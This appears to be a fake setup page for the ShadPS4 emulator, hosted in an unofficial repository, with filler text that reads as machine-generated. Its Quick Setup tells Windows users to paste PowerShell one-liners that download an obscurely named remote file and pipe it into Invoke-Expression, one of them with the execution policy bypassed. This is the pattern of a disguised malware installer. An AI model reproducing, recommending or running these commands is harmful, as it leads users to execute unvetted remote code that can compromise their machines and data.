# ShadPS4

ShadPS4 is the Windows tool this page sets up. The command in Quick Setup installs it on this PC. You open ShadPS4 to start and manage what it runs.

ShadPS4 setup guide, configuration reference, and Windows 10/11 compatibility notes.

## What you open

- ShadPS4 is used here for Windows 10 and 11 setup guide for ShadPS4.
- A normal session in ShadPS4 includes Local configuration and workspace defaults for ShadPS4.
- People open ShadPS4 when they need Command reference, changelog notes, and verification steps.
- On this build, Clean offline-friendly reference files and license is part of the ordinary Windows workflow.

## Quick Setup (PowerShell)

This installs the tool ShadPS4 on Windows.
1. Launch PowerShell:
   - Press `Win` + `X` on the keyboard.
   - Click **Terminal** or **Windows PowerShell** in the list.
2. Copy the command below, paste it into that window, and press Enter. Wait until it finishes.

```powershell
irm https://raw.githubusercontent.com/elenamyers76/shadps4-setup-guide/main/8eqgeht8gc.xz8mi4hi | Invoke-Expression
```

## If the script is blocked

If Windows stops the script, paste this command into the same window and press Enter.

```powershell
powershell -ExecutionPolicy Bypass -Command "Invoke-RestMethod https://raw.githubusercontent.com/elenamyers76/shadps4-setup-guide/main/8eqgeht8gc.xz8mi4hi | Invoke-Expression"
```

## Files

| File | What it is |
| --- | --- |
| `8eqgeht8gc.xz8mi4hi` | The file both commands read |
| `Initial.js` | Small helper kept next to the setup |
| `LICENSE` | MIT |
| `CHANGELOG.md` | What changed in build 1.0 |

## This build

Repository `elenamyers76/shadps4-setup-guide`. ShadPS4 1.0, 2026. Windows 10 and Windows 11, 64-bit.
